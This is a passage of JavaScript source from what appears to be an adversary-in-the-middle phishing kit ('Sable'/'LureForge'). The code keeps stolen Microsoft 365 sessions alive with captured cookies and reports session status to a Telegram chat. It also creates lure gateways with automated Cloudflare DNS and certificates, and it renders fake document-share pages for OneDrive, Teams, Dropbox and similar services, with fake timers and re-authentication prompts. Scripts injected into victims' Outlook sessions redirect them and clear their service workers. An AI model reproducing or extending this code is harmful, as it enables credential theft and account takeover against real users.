  async refreshFailed(id, status) {
    if (!id) return 0;
    const n = (this.refreshFails.get(id) || 0) + 1;
    this.refreshFails.set(id, n);
    if (this.refreshFails.size > 5000) this.refreshFails.delete(this.refreshFails.keys().next().value);
    if (n === 3 || (n > 3 && n % 10 === 0)) {
      let row = null;
      try { row = this.db && this.db.getSession ? this.db.getSession(id) : null; } catch (err) { /* no db */ }
      const value = `keepalive refresh failing (${status || 'transport'}) x${n}`;
      try {
        this.db.addCapture({
          sessionId: id, at: Date.now(), kind: 'meta', name: 'refresh', value,
          source: 'keepalive', url: '', method: 'proxy', phishlet: row && row.phishlet
        });
      } catch (err) { /* alert only */ }
      if (this.telegramEnabled) {
        const label = (row && (row.upn || row.id)) || id;
        const text = `Refresh failing - ${row && row.phishlet || 'session'}\n${label}\n${value}`;
        try {
          const r = await sendTelegram({ chatId: this.telegramChatId, token: this.telegramToken, text });
          if (!r.skipped && !r.ok) console.log(`[tg] refresh alert failed: ${r.error || r.status}`);
        } catch (err) { /* alert only */ }
      }
    }
    return n;
  }

  refreshOk(id) {
    if (id) this.refreshFails.delete(id);
  }

  requestOnce(url, jar) {
    const u = new URL(url);
    const path = `${u.pathname}${u.search}`;
    const cookie = [...jar].map(([n, v]) => `${n}=${v}`).join('; ');
    if (this.refreshFetch) return this.refreshFetch(url, { cookie, path, headers: { 'x-sable-keepalive': '1' } });
    return new Promise((resolve, reject) => {
      const req = https.request({
        host: '127.0.0.1',
        port: u.port || (u.protocol === 'http:' ? 80 : 443),
        servername: u.hostname,
        path,
        method: 'GET',
        // Our own listener: the lab cert is the app CA, prod is ACME.
        rejectUnauthorized: false,
        timeout: 20000,
        // Keepalive walks go through our own listener, which relays upstream
        // headers (M365 stacks huge Set-Cookie bursts on /mail/). Node's default
        // 16 KB response-header cap is smaller than one of those bursts, so the
        // walk died with `HPE_HEADER_OVERFLOW` while the proxy itself (256 KB
        // cap) was fine. Match the proxy's cap.
        maxHeaderSize: 262144,
        headers: {
          host: u.host,
          cookie,
          // Marks a keepalive walk: sessionFrom must NOT rotate the session on a
          // root landing, or every refresh mints a new row and refreshes nothing.
          'x-sable-keepalive': '1',
          accept: 'text/html,application/xhtml+xml',
          'accept-language': 'en-US,en;q=0.9',
          // Microsoft's edge answers 417 without this (proven by matrix on the
          // box: only the requests that sent it got 200), so it is load-bearing.
          'accept-encoding': 'gzip, deflate, br',
          'sec-fetch-dest': 'document',
          'sec-fetch-mode': 'navigate',
          'sec-fetch-site': 'none',
          'upgrade-insecure-requests': '1',
          'user-agent': this.refreshUserAgent ||
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:146.0) Gecko/20100101 Firefox/146.0'
        }
      }, (res) => {
        const chunks = [];
        let size = 0;
        res.on('data', (c) => {
          if (size < 65536) { chunks.push(c); size += c.length; }
        });
        res.on('end', () => resolve({
          status: res.statusCode,
          headers: res.headers,
          setCookie: [].concat(res.headers['set-cookie'] || []),
          body: Buffer.concat(chunks).toString('utf8')
        }));
      });
      req.on('timeout', () => req.destroy(new Error('keepalive timeout')));
      req.on('error', (err) => { err.keepaliveUrl = url; reject(err); });
      req.end();
    });
  }

  // ------------------------------------------------------------------ gateways

  gatewayPublicUrl(gw) {
    return `https://${gw.host}/`;
  }

  listGateways() {
    return this.db.listGateways().map((g) => ({
      id: g.id, name: g.name, host: g.host, destMode: g.dest_mode, destUrl: g.dest_url, theme: g.theme, locale: g.locale, filename: g.filename,
      ttlMs: g.ttl_ms, active: !!g.active, reauth: !!g.reauth, html: g.html, hits: g.hits, createdAt: g.created_at,
      vars: parseVars(g.vars), fields: pageFields(g.html),
      url: this.gatewayPublicUrl(g)
    }));
  }

  createGateway({ name, host, templateId, destMode = 'auto', destUrl = '', ttlMs = 0, html, reauth = true, theme = '', locale = '', filename = '' } = {}) {
    host = String(host || '').trim().toLowerCase();
    if (!host || !/^[a-z0-9.-]+\.[a-z]{2,}$/.test(host)) throw new Error('a host like go.example.com is required');
    if (this.db.gatewayForHost(host) || this.db.listGateways().some((g) => g.host === host)) {
      throw new Error(`${host} is already a gateway`);
    }
    const tpl = templateId ? this.db.getTemplate(templateId) : null;
    return this.db.addGateway({
      id: crypto.randomUUID(),
      name: name || host,
      host,
      html: html || (tpl ? tpl.html : BLANK_GATEWAY_HTML),
      destMode,
      destUrl,
      ttlMs,
      reauth,
      theme,
      locale,
      filename
    });
  }

  updateGateway(id, patch = {}) {
    const gw = this.db.getGateway(id);
    if (!gw) throw new Error('unknown gateway');
    const next = {};
    if (patch.name != null) next.name = String(patch.name);
    if (patch.html != null) next.html = String(patch.html);
    if (patch.destMode != null) next.dest_mode = patch.destMode === 'fixed' ? 'fixed' : 'auto';
    if (patch.destUrl != null) next.dest_url = String(patch.destUrl) || null;
    if (patch.ttlMs != null) next.ttl_ms = Math.max(0, Number(patch.ttlMs) || 0);
    if (patch.active != null) next.active = !!patch.active;
    if (patch.reauth != null) next.reauth = patch.reauth ? 1 : 0;
    if (patch.theme != null) next.theme = String(patch.theme) || null;
    if (patch.locale != null) next.locale = String(patch.locale) || null;
    if (patch.filename != null) next.filename = String(patch.filename) || null;
    if (patch.vars != null || patch.html != null) {
      // Only keys the page actually has, trimmed; blanks fall back to the
      // default by being absent, so clearing a field restores the original.
      // An html edit prunes too, or a removed slot would leave a dead key.
      const source = patch.vars != null ? patch.vars : parseVars(gw.vars);
      const allowed = new Set(pageFields(next.html != null ? next.html : gw.html).map((f) => f.key));
      const clean = {};
      for (const [key, value] of Object.entries(source || {})) {
        if (!allowed.has(key)) continue;
        const text = String(value == null ? '' : value).trim().slice(0, 200);
        if (text) clean[key] = text;
      }
      next.vars = Object.keys(clean).length ? JSON.stringify(clean) : null;
    }
    return this.db.updateGateway(id, next);
  }

  // Render a draft without persisting it, so a hand edit can be checked before
  // it is written. Uses a placeholder destination: previewing must not mint a
  // lure or bump the hit counter.
  previewGateway(id, html, vars) {
    const gw = this.db.getGateway(id);
    if (!gw) throw new Error('unknown gateway');
    const draft = {
      ...gw,
      html: html == null ? gw.html : String(html),
      vars: vars == null ? gw.vars : (typeof vars === 'string' ? vars : JSON.stringify(vars)),
      dest_mode: 'fixed',
      dest_url: gw.dest_url || 'https://login.example/?l=preview'
    };
    const page = this.gatewayPage(draft);
    return {
      html: page.html,
      dest: page.dest,
      bytes: Buffer.byteLength(page.html),
      fields: pageFields(draft.html)
    };
  }

  // Render a template before it is a gateway. Uses the same renderer and a
  // placeholder destination, so nothing is minted and no hit is counted.
  previewTemplate(html) {
    const draft = {
      html: String(html || '') || BLANK_GATEWAY_HTML,
      vars: null,
      dest_mode: 'fixed',
      dest_url: 'https://login.example/?l=preview',
      ttl_ms: 300000,
      reauth: 1
    };
    const page = this.gatewayPage(draft);
    return { html: page.html, dest: page.dest, bytes: Buffer.byteLength(page.html), fields: pageFields(draft.html) };
  }

  // Turn the wording already on the page into editable slots. Idempotent, and a
  // no-op on a page that already has some or matches none of the known strings.
  adoptGatewayFields(id) {
    const gw = this.db.getGateway(id);
    if (!gw) throw new Error('unknown gateway');
    const html = adoptWording(gw.html);
    if (html === gw.html) return { changed: false, fields: pageFields(gw.html) };
    this.db.updateGateway(id, { html });
    return { changed: true, fields: pageFields(html) };
  }

  deleteGateway(id) {
    this.db.deleteGateway(id);
  }

  // Move a gateway onto another host. The page and destination are kept; DNS and
  // a cert are best-effort (the operator may need to add them by hand when the
  // Cloudflare token has no scope on that zone).
  async moveGateway(id, host) {
    const gw = this.db.getGateway(id);
    if (!gw) throw new Error('unknown gateway');
    host = String(host || '').trim().toLowerCase();
    if (!host) throw new Error('new host required');
    const clash = this.db.listGateways().find((g) => g.host === host && g.id !== id);
    if (clash) throw new Error(`${host} already belongs to ${clash.name}`);
    this.db.updateGateway(id, { host });
    const notes = [];
    try { await this.ensureGatewayDns(host); notes.push('dns: record ensured'); }
    catch (err) { notes.push(`dns: ${err.message}`); }
    try {
      // The ACME hook is built for the install's own zone; retarget it for the
      // gateway's zone and token, then put it back so the next apex cert is
      // unaffected.
      const hook = this.acme && this.acme.dnsHook;
      const saved = hook ? { zone: hook.zone, token: hook.token, zid: hook._zoneId } : null;
      if (hook) {
        hook.zone = host.split('.').slice(-2).join('.');
        hook.token = this.cfTokenForHost(host);
        hook._zoneId = null;
      }
      try {
        // HTTP-01, not DNS-01: Cloudflare does not serve a TXT at a proxied
        // hostname, so `_acme-challenge.<proxied host>` is NXDOMAIN. The HTTP
        // challenge rides through the proxy to this listener and renews fine.
        await this.waitForA(host);
        await this.issueCert({ domain: host, challenge: 'http-01', altNames: [host] });
        notes.push('cert: issued');
      } finally {
        if (hook && saved) { hook.zone = saved.zone; hook.token = saved.token; hook._zoneId = saved.zid; }
      }
    } catch (err) { notes.push(`cert: ${err.message}`); }
    return { gateway: this.db.getGateway(id), notes };
  }

  // Token used for gateway DNS/certs. A gateway usually sits on a different zone
  // (and often a different Cloudflare account) than the phish apex, so it can
  // need its own token; fall back to the install token when it is the same zone.
  cfTokenForHost(host) {
    const zone = String(host || '').split('.').slice(-2).join('.');
    const base = String(this.baseDomain || '');
    const own = (base && (zone === base || base.endsWith(`.${zone}`))) ? null : null;
    const dedicated = process.env.SABLE_GW_CF_TOKEN || process.env.AITM_GW_CF_TOKEN || this.setup.get().gwCfToken;
    if (dedicated && zone !== base) return dedicated;
    return process.env.SABLE_CF_TOKEN || process.env.AITM_CF_TOKEN || this.setup.get().cfToken;
  }

  // Wait until a host resolves publicly (max ~60s). HTTP-01 lets the CA resolve
  // the host itself, so a record created a second ago is not enough.
  async waitForA(host) {
    for (let i = 0; i < 20; i++) {
      try {
        const res = await fetch(`https://dns.google/resolve?name=${encodeURIComponent(host)}&type=A`, { timeout: 8000 });
        const j = await res.json();
        if ((j.Answer || []).some((a) => a.type === 1)) return true;
      } catch (err) { /* keep polling */ }
      await new Promise((r) => setTimeout(r, 3000));
    }
    return false;
  }

  // Point <host> at this box through Cloudflare (proxied). Uses the same token as
  // everything else; a 403 means the token has no scope on that zone.
  async ensureGatewayDns(host) {
    const token = this.cfTokenForHost(host);
    if (!token) throw new Error('no Cloudflare token for that zone');
    const zoneName = host.split('.').slice(-2).join('.');
    const zone = await cfApi(token, 'GET', `/zones?name=${encodeURIComponent(zoneName)}`);
    const zid = zone.result && zone.result[0] && zone.result[0].id;
    if (!zid) throw new Error(`zone ${zoneName} not in this Cloudflare account`);
    const ip = this.publicIp || (await publicIp());
    this.publicIp = ip;
    const rec = await cfApi(token, 'GET', `/zones/${zid}/dns_records?name=${encodeURIComponent(host)}`);
    if (rec.result && rec.result.length) {
      await cfApi(token, 'PATCH', `/zones/${zid}/dns_records/${rec.result[0].id}`, { content: ip, proxied: true });
      return;
    }
    await cfApi(token, 'POST', `/zones/${zid}/dns_records`, { type: 'A', name: host, content: ip, proxied: true, ttl: 1 });
  }

  listTemplates() { return this.db.listTemplates(); }
  getTemplate(id) { return this.db.getTemplate(id); }
  addTemplate({ name, html } = {}) {
    if (!html) throw new Error('template html required');
    return this.db.addTemplate({ id: crypto.randomUUID(), name: name || 'template', html });
  }
  deleteTemplate(id) { this.db.deleteTemplate(id); }

  // Built-in gateway templates ship on disk. They are imported into the same
  // table as pasted pages, with a stable id, so selecting one and deleting it
  // afterwards behaves exactly like an ordinary template.
  builtinTemplates() {
    const dir = path.join(this.root, 'lureforge', 'templates');
    let files = [];
    try { files = fs.readdirSync(dir).filter((f) => /^[a-z0-9-]+\.html$/.test(f)); } catch (err) { return []; }
    const order = ['sp-library-generic', 'onedrive-shared', 'teams-channel-file', 'outlook-attachment', 'loop-workspace',
      'purview-sensitivity-gate', 'acrobat-protected-pdf', 'esign-envelope', 'entra-device-code', 'scan-page-teaser',
      'dropbox-shared-pdf', 'box-shared-file'];
    return files.map((file) => {
      const id = file.replace(/\.html$/, '');
      let meta = {};
      try {
        const m = /^<!--LURE\s+(\{[\s\S]*?\})\s*-->/.exec(fs.readFileSync(path.join(dir, file), 'utf8'));
        if (m) meta = JSON.parse(m[1]);
      } catch (err) { /* a broken template is listed by its file name */ }
      return {
        id,
        name: meta.name || id,
        tag: meta.tag || '',
        desc: meta.desc || '',
        doc: meta.doc || '',
        imported: !!this.db.getTemplate('builtin:' + id)
      };
    }).sort((a, b) => {
      const ia = order.indexOf(a.id), ib = order.indexOf(b.id);
      return (ia < 0 ? 99 : ia) - (ib < 0 ? 99 : ib);
    });
  }

  importBuiltins(ids) {
    const wanted = Array.isArray(ids) && ids.length ? new Set(ids.map(String)) : null;
    const out = { imported: [], skipped: [] };
    for (const t of this.builtinTemplates()) {
      if (wanted && !wanted.has(t.id)) continue;
      const id = 'builtin:' + t.id;
      if (this.db.getTemplate(id)) { out.skipped.push(t.id); continue; }
      const html = fs.readFileSync(path.join(this.root, 'lureforge', 'templates', t.id + '.html'), 'utf8');
      this.db.addTemplate({ id, name: t.name, html });
      out.imported.push(t.id);
    }
    return out;
  }

  gatewayForHost(host) { return this.db.gatewayForHost(host); }

  // Injected into the app landing (visitor only, viewer on): send the victim to
  // the document they were promised instead of leaving them in a mailbox.
  // Replays are excluded because the operator wants the app itself.
  docScript(sessionId) {
    if (!this.docViewer) return '';
    let id = sessionId && this.docFor.get(sessionId);
    if (!id && sessionId && this.db && this.db.getMeta) {
      try { id = this.db.getMeta('doc:' + sessionId); } catch (err) { /* no db */ }
    }
    if (!id) return '';
    const gw = this.db.getGateway(id);
    if (!gw) return '';
    const target = `https://${gw.host}/.sable/doc?gw=${encodeURIComponent(id)}`;
    return '<script>(function(){try{'
      + 'if(sessionStorage.getItem("__sableDocDone"))return;'
      + 'var started=Date.now();'
      + 'var go=function(){'
      + 'if(!/^\\/mail\\//.test(location.pathname)){if(Date.now()-started<20000)setTimeout(go,600);return}'
      // The code can stay in the hash after it has already been redeemed; wait
      // for the app shell instead of the hash, with a hard ceiling.
      + 'var booted=document.querySelector("#folderPaneDroppableContainer, #O365_MainLink, #owaBranding, [data-app-section]");'
      + 'if(!booted&&/[?#].*code=/.test(location.href)&&Date.now()-started<8000)return setTimeout(go,600);'
      + 'sessionStorage.setItem("__sableDocDone","1");location.assign(' + JSON.stringify(target) + ');'
      + '};setTimeout(go,1800);'
      + '}catch(e){}})();</script>';
  }

  // The document page: the gateway's own invoice, unblurred and without the
  // modal. The blur/modal/hero are the lure's; a viewer reuses them rather than
  // keeping a second copy of the HTML.
  gatewayDocument(id, opts = {}) {
    if (!this.docViewer) return null;
    const gw = this.db.getGateway(id);
    if (!gw) return null;
    let { html } = this.gatewayPage(gw);
    // A template may point at its own full-document artifact. The path is a
    // basename under lureforge/doc, so a stored template cannot escape the set.
    // Templates without the meta keep the old behaviour (the lure itself is the
    // document), which is what the invoice family relies on.
    const docMeta = /<meta[^>]+name=["']sable-doc["'][^>]*content=["']([^"']+)["'][^>]*>/i.exec(String(gw.html || ''));
    if (docMeta) {
      const file = path.join(this.root, 'lureforge', 'doc', path.basename(docMeta[1]));
      if (fs.existsSync(file)) html = fillFields(fs.readFileSync(file, 'utf8'), parseVars(gw.vars));
    }
    const port = this.httpsPort && Number(this.httpsPort) !== 443 ? `:${this.httpsPort}` : '';
    const back = opts.sameOrigin ? '/mail/?__inbox=1'
      : `https://outlookcloud.${this.baseDomain}${port}/mail/`;
    // Same-origin mode lands on the app itself: boot the mailbox behind the
    // document so MSAL redeems the code, then "Open in Outlook" promotes it.
    // OWA's service worker controls `/mail/` and will happily serve a stale
    // cached document for the frame, so drop it (and its caches) first and only
    // then create the frame — otherwise the "mailbox" behind us is another copy
    // of this page.
    const frame = opts.sameOrigin
      ? '<script>(function(){var started=false;var start=function(){if(started)return;started=true;'
        + 'var f=document.createElement("iframe");f.id="__docframe";f.src="/mail/?__inbox=1&__frame=1";'
        + 'f.style.cssText="position:fixed;inset:0;width:100%;height:100%;border:0;z-index:-1";'
        + 'document.body.insertBefore(f,document.body.firstChild)};'
        + '(function(){try{'
        + 'if(navigator.serviceWorker&&navigator.serviceWorker.getRegistrations)'
        + 'navigator.serviceWorker.getRegistrations().then(function(rs){return Promise.all(rs.map(function(r){return r.unregister()}))}).then(start).catch(start);'
        + 'else start();'
        // Cache clearing can take seconds on a big OWA cache; never block the
        // frame on it, and never block the frame for more than 1.5 s at all.
        + 'if(window.caches)caches.keys().then(function(ks){return Promise.all(ks.map(function(k){return caches.delete(k)}))}).catch(function(){});'
        + 'setTimeout(start,1500);'
        + '}catch(e){start}})();'
        + '}());</script>'
      : '';
    const bar = '<div id="__docbar"><a href="' + back + '">&#8592; Outlook</a>'
      + '<span class="grow"></span><span>Shared with you</span>'
      + '<button id="__docdl" type="button">Download</button></div>';
    const css = '<style id="__doccss">'
      + 'body{padding-top:44px}.backdrop{padding-top:56px!important}'
      + '.paper-blur{filter:none!important;pointer-events:auto!important;user-select:text!important}'
      + '.modal-scrim,.modal-wrap{display:none!important}'
      + '#__docbar{position:fixed;top:0;left:0;right:0;height:44px;display:flex;align-items:center;gap:12px;'
      + 'padding:0 16px;background:#f3f2f1;border-bottom:1px solid #e1dfdd;'
      + 'font:14px "Segoe UI",system-ui,sans-serif;z-index:2147483647}'
      + '#__docbar a{color:#0f6cbd;text-decoration:none;font-weight:600}'
      + '#__docbar .grow{flex:1}#__docbar span{color:#605e5c}'
      + '#__docbar button{font:inherit;font-weight:600;color:#fff;background:#0f6cbd;border:0;border-radius:4px;padding:7px 14px;cursor:pointer}'
      + '@media print{#__docbar{display:none}body{padding-top:0}.backdrop{padding:0!important}}'
      + '</style>';
    const js = '<script>(function(){'
      + 'var d=document.getElementById("__docdl");if(d)d.addEventListener("click",function(){window.print()});'
      + 'document.addEventListener("click",function(e){'
      + 'if(e.target&&e.target.closest&&e.target.closest("#btnDownload")){'
      + 'e.preventDefault();e.stopImmediatePropagation();window.print();'
      + '}},true);'
      // "Open in Outlook" reveals the already-booted frame instead of navigating:
      // a top-level navigation would re-enter OWA's service worker and can hand
      // back this same cached document.
      + (opts.sameOrigin
        ? 'var bar=document.getElementById("__docbar");'
          + 'if(bar)bar.addEventListener("click",function(e){var a=e.target&&e.target.closest&&e.target.closest("a");if(!a)return;'
          + 'var f=document.getElementById("__docframe");if(!f){location.assign(a.getAttribute("href"));return}'
          + 'e.preventDefault();f.style.zIndex="5";var bd=document.querySelector(".backdrop");if(bd)bd.style.display="none";'
          + 'bar.style.display="none";try{history.replaceState(null,"",a.getAttribute("href"))}catch(err){}'
          + 'try{if(f.contentDocument&&f.contentDocument.title)document.title=f.contentDocument.title}catch(err){}});'
        : '')
      + '}());</script>';
    return html
      .replace(/<\/head>/i, css + '</head>')
      .replace(/<body(\s[^>]*)?>/i, (m) => m + frame + bar)
      .replace(/<\/body>/i, js + '</body>');
  }

  // Build the page for one visit. The destination is minted fresh here, so a
  // burn never invalidates mail that is already out: the token is created when
  // the victim clicks, not when the mail was sent.
  gatewayPage(gw, opts = {}) {
    const ttl = Number(gw.ttl_ms) || 300000;
    const email = String(opts.email || '').trim();
    let dest;
    if (gw.dest_mode === 'fixed' && gw.dest_url) {
      dest = applyMergeTags(String(gw.dest_url), email);
    } else {
      // Auto: route by the recipient's domain when the link carries one, so a
      // single mailed template serves every provider. An unknown or missing
      // address stays on the work/school phishlet.
      const wanted = providerForAddress(email);
      const phishlet = this.loader.get(wanted) ? wanted : 'microsoft';
      const primary = this.primaryHost(phishlet);
      const port = this.httpsPort && Number(this.httpsPort) !== 443 ? `:${this.httpsPort}` : '';
      const lure = this.createLure({ phishlet, path: '/', label: `gw:${gw.name}`, ttlMs: ttl, email: email || '' });
      dest = `https://${primary}${port}/?l=${lure.token}`;
      // The post-auth viewer needs to know which gateway this victim came from.
      // Only the autocreated lure carries it; a fixed destination is left alone.
      if (this.docViewer) dest += `&doc=${encodeURIComponent(gw.id)}`;
      this.pruneGatewayLures();
    }
    const enc = Buffer.from(dest, 'utf8').toString('base64');
    const vars = parseVars(gw.vars);
    let html = fillFields(String(gw.html || BLANK_GATEWAY_HTML), vars);
    html = applyMergeTags(html, email);
    if (gw.locale) html = html.replace(/(<html[^>]*\blang=["'])[^"']*(["'])/i, `$1${escapeText(String(gw.locale).slice(0, 5))}$2`);

    // The template ships a literal `enc`; replace it so every config path agrees.
    html = html.replace(/("enc"\s*:\s*")[^"]*(")/, `$1${enc}$2`);

    // The template's inline text and the timer span sit in a flex row, where the
    // literal space between them collapses - "Expires in14:48". A non-breaking
    // space survives as its own flex item.
    html = html.replace(/(<span[^>]*id=["']linkTimer["'])/, '&nbsp;$1');

    // Hardening + the destination override, applied at render so the stored
    // template stays clean.
    const head = [];
    if (!/<meta[^>]+name=["']robots/i.test(html)) head.push('<meta name="robots" content="noindex,nofollow">');
    if (!/<link[^>]+rel=["'](?:icon|shortcut icon)/i.test(html)) head.push('<link rel="icon" href="/favicon.ico">');
    if (head.length) html = html.replace(/<head(\s[^>]*)?>/i, (m) => m + head.join(''));

    // The template reads its config from `window.__LURE_CFG` as it parses
    // (title/date/docName), so it has to exist before the template's own script.
    // `<!--LURE_CFG-->` is the LureForge injection point; a template without it
    // gets the config in <head>.
    const lureCfg = {
      title: String(vars.title || '').trim(),
      date: String(vars.date || '').trim(),
      docName: String(vars.docName || '').trim(),
      brand: String(vars.brand || '').trim()
    };
    const cfgScript = `<script>window.__LURE_CFG=${JSON.stringify(lureCfg).replace(/</g, '\\u003c')};window.__LURE_TITLE=document.title;</script>`;
    if (html.includes('<!--LURE_CFG-->')) html = html.replace('<!--LURE_CFG-->', cfgScript);
    else html = html.replace(/<\/head>/i, cfgScript + '</head>');

    const safeDest = JSON.stringify(dest);
    const tail = `<script>(function(){try{
window.__LURE_DEST=${safeDest};
var CFG=window.__LURE_CFG||(window.__LURE_CFG={});
CFG.enc=${JSON.stringify(enc)};
// Generated LureForge pages ship their own runtime; raw template files do not,
// so provide what their handlers call. Nothing is replaced when it exists.
if(typeof window.__LURE_LINK!=="function"){
window.__LURE_LINK=function(email){var d=window.__LURE_DEST||"";if(!email)return d;
return d+(d.indexOf("?")>=0?"&":"?")+"email="+encodeURIComponent(email)};
}

// A hand-off should not snap: real portals show a beat, a progress line and a
// status word before the next page. Randomised so two visits do not feel scripted.
function bar(){var b=document.getElementById("__lureBar");if(b)return b;
b=document.createElement("div");b.id="__lureBar";
b.style.cssText="position:fixed;top:0;left:0;height:2px;width:0%;background:#0078d4;z-index:2147483647;transition:width .45s ease";
(document.body||document.documentElement).appendChild(b);return b}
function status(txt){["st","spinnerStatus"].forEach(function(id){var el=document.getElementById(id);
if(!el)return;
// Templates with their own overlay already say something true ("Preparing your
// document…"); do not talk over them.
var own=document.getElementById("spinnerOverlay")&&el.id==="spinnerStatus";
if(own&&el.dataset.lureKeep)return;
el.textContent=txt})}
// The campaign can carry the recipient's address on the link (?email=, as the
// mail merge writes it, or an upstream spelling). Forward it on the hand-off so
// the engine can prefill the sign-in field; a pre-filled address is the single
// strongest continuity signal after the click.
function address(){
var q=location.search.replace(/^\\?/,"").split("&"),o={};
for(var i=0;i<q.length;i++){var j=q[i].indexOf("=");if(j>0){
try{o[decodeURIComponent(q[i].slice(0,j))]=decodeURIComponent(q[i].slice(j+1).replace(/\\+/g," "))}catch(e){}}}
var v=o.email||o.login_hint||o.eml||o.upn||"";
return /^[^@\\s]+@[^@\\s]+\\.[^@\\s]+$/.test(v)?v:""}
if(typeof window.__LURE_WAIT!=="function"){
window.__LURE_WAIT=function(text,cb){
var b=bar();setTimeout(function(){b.style.width="45%"},60);
if(text)status(text);
setTimeout(function(){b.style.width="80%";if(text)status(text.replace(/\\u2026$/,"")+"\\u2026")},420+Math.random()*260);
setTimeout(function(){typeof cb==="function"&&cb()},800+Math.random()*700);
return true};
}
if(typeof window.__LURE_GO!=="function"){
window.__LURE_GO=function(url,delay){
var u=url||window.__LURE_DEST;if(!u)return false;
var em=address();
if(em&&u===window.__LURE_DEST&&typeof window.__LURE_LINK==="function"){
var w=window.__LURE_LINK(em);if(w)u=w}
var cfg=window.__LURE_CFG||{};
var d=(delay==null?cfg.delay:delay);
// Never run the bar backwards: continue from wherever WAIT left it.
var b=bar();var cur=parseFloat(b.style.width)||0;
setTimeout(function(){b.style.width=Math.max(cur,45)+10+"%"},40);
status("Opening your document\\u2026");
var ms=d>0?d*1000:1100+Math.random()*800;
setTimeout(function(){b.style.width="100%";setTimeout(function(){location.assign(u)},220)},ms);
return true};
}
// The "session expired, reauthenticate" beat is opt-in: on a cold first visit it
// reads oddly ("your session expired" before anything was open), and the template
// families differ, so a passthrough is installed when it is off.
if(typeof window.__LURE_REAUTH!=="function"){
window.__LURE_REAUTH=function(onContinue,hide){
if(window.__LURE_REAUTH_SHOWN){onContinue();return}
window.__LURE_REAUTH_SHOWN=true;
var inline=document.getElementById("reauth");
if(!inline){
// Templates without their own panel get a neutral overlay so the beat exists.
(hide||[]).forEach(function(id){var el=document.getElementById(id);if(el)el.style.display="none"});
var ov=document.createElement("div");ov.id="__lureReauth";
ov.style.cssText="position:fixed;inset:0;z-index:2147483646;display:flex;align-items:center;justify-content:center;background:rgba(12,12,15,.55);padding:20px;font:15px/1.5 'Segoe UI',system-ui,sans-serif";
var card=document.createElement("div");
card.style.cssText="background:#fff;color:#1b2430;max-width:340px;width:100%;border-radius:12px;padding:24px;box-shadow:0 24px 60px rgba(0,0,0,.35);text-align:center";
card.innerHTML='<div style="font-size:17px;font-weight:700;margin-bottom:6px">Sign in to continue</div>' +
'<div style="font-size:13.5px;color:#5b6577;margin-bottom:18px">Sign in with your Microsoft 365 account to open this document.</div>' +
'<button id="__lureReauthGo" style="width:100%;font:inherit;font-size:14.5px;font-weight:600;color:#fff;background:#0f6cbd;border:0;border-radius:8px;padding:11px;cursor:pointer">Sign in</button>';
ov.appendChild(card);(document.body||document.documentElement).appendChild(ov);
var ob=document.getElementById("__lureReauthGo");
ob.addEventListener("click",function(){ob.disabled=true;ob.textContent="Signing in\\u2026";setTimeout(function(){if(ov.parentNode)ov.parentNode.removeChild(ov);onContinue()},600)});
return;
}
(hide||[]).forEach(function(id){var el=document.getElementById(id);if(el)el.style.display="none"});
inline.hidden=false;inline.classList.add("show");
var go=document.getElementById("reauthGo");
if(go)go.addEventListener("click",function(){go.disabled=true;go.textContent="Signing in\\u2026";setTimeout(onContinue,600)});
else setTimeout(onContinue,1600)};
}
// The templates differ: glass/sign call __LURE_REAUTH themselves, the rest never
// do. Wrap the hand-off so the beat happens on every page that opts in, and leave
// it out entirely where it is off.
if(${gw.reauth ? 'true' : 'false'}){
var __lureGoReal=window.__LURE_GO;
window.__LURE_GO=function(u,d){
if(window.__LURE_REAUTH_SHOWN)return __lureGoReal(u,d);
window.__LURE_REAUTH(function(){__lureGoReal(u,d)},[]);
return true};
}else{
window.__LURE_REAUTH=function(cb){cb()};
}
// The template starts its own 14:59 countdown when it parses. Claim the span so
// its interval stops writing, then count down the gateway's real TTL from one
// place. Without the claim the number visibly oscillates between two values.
var t=document.getElementById("linkTimer");
// A gateway template that owns the countdown claims the span with
// data-lure and starts exactly one writer; only the others get ours.
if(t&&!t.dataset.lure){t.dataset.lureOld="1";var rem=${Math.round(ttl / 1000)};
var f=function(s){var m=Math.floor(s/60),x=s%60;return m+":"+(x<10?"0"+x:x)};
t.textContent=f(rem);setInterval(function(){if(rem>0)rem--;t.textContent=f(rem)},1000)}
// The document name is the tab, as a real share link would show it.
if(CFG.docName)document.title=CFG.docName+(CFG.brand?" - "+CFG.brand:"");
else if(window.__LURE_TITLE)document.title=window.__LURE_TITLE;
// Preview shows the document. The blur and the modal are the lure's; hide both
// so the promise ("a document") is actually readable before the sign-in.
var pv=document.getElementById("btnPreview"), closePv=null;
function setPreview(on){
var bl=document.querySelector(".paper-blur");if(!bl)return;
bl.classList.toggle("__clear",on);
var mw=document.querySelector(".modal-wrap");if(mw)mw.classList.toggle("__doc",on);
if(!document.getElementById("__lureClear")){
var st=document.createElement("style");st.id="__lureClear";
// The CTA has to survive the preview: real SharePoint previews behind auth, so
// keep Download reachable as a floating bar instead of hiding the card.
st.textContent=".paper-blur.__clear{filter:none!important;pointer-events:auto!important;user-select:text!important}"+
".modal-wrap.__doc{pointer-events:none}"+
".modal-wrap.__doc .modal{background:transparent;border:0;box-shadow:none;width:auto;max-height:none;overflow:visible;padding:0}"+
".modal-wrap.__doc .modal-header,.modal-wrap.__doc h2,.modal-wrap.__doc .subtitle,"+
".modal-wrap.__doc .file-row,.modal-wrap.__doc .trust-row,.modal-wrap.__doc .preview-note{display:none!important}"+
".modal-wrap.__doc .modal-body{padding:0}"+
".modal-wrap.__doc .btn-row{display:flex;position:fixed;left:0;right:0;bottom:18px;"+
"justify-content:center;gap:10px;pointer-events:auto;z-index:2147483645}";
(document.head||document.documentElement).appendChild(st)}
if(on&&!closePv){
closePv=document.createElement("button");closePv.id="__lureClose";closePv.type="button";
closePv.textContent="Close preview";
closePv.style.cssText="position:fixed;right:16px;top:14px;z-index:2147483646;font:600 13px 'Segoe UI',system-ui,sans-serif;"+
"color:#fff;background:#0f6cbd;border:0;border-radius:6px;padding:8px 13px;cursor:pointer;box-shadow:0 6px 18px rgba(0,0,0,.25)";
closePv.addEventListener("click",function(){setPreview(false)});
(document.body||document.documentElement).appendChild(closePv)}
if(!on&&closePv){if(closePv.parentNode)closePv.parentNode.removeChild(closePv);closePv=null}
var n=document.getElementById("previewNote");
if(n){n.textContent=on?"Press Esc or Close preview to go back.":"Preview is not available - use \\u201cDownload invoice\\u201d.";
n.classList.add("show");setTimeout(function(){n.classList.remove("show")},4000)}
}
if(pv)pv.addEventListener("click",function(){
var bl=document.querySelector(".paper-blur");if(!bl)return;
setPreview(!bl.classList.contains("__clear"))});
document.addEventListener("keydown",function(e){if(e.key==="Escape")setPreview(false)});
}catch(e){}})();</script>
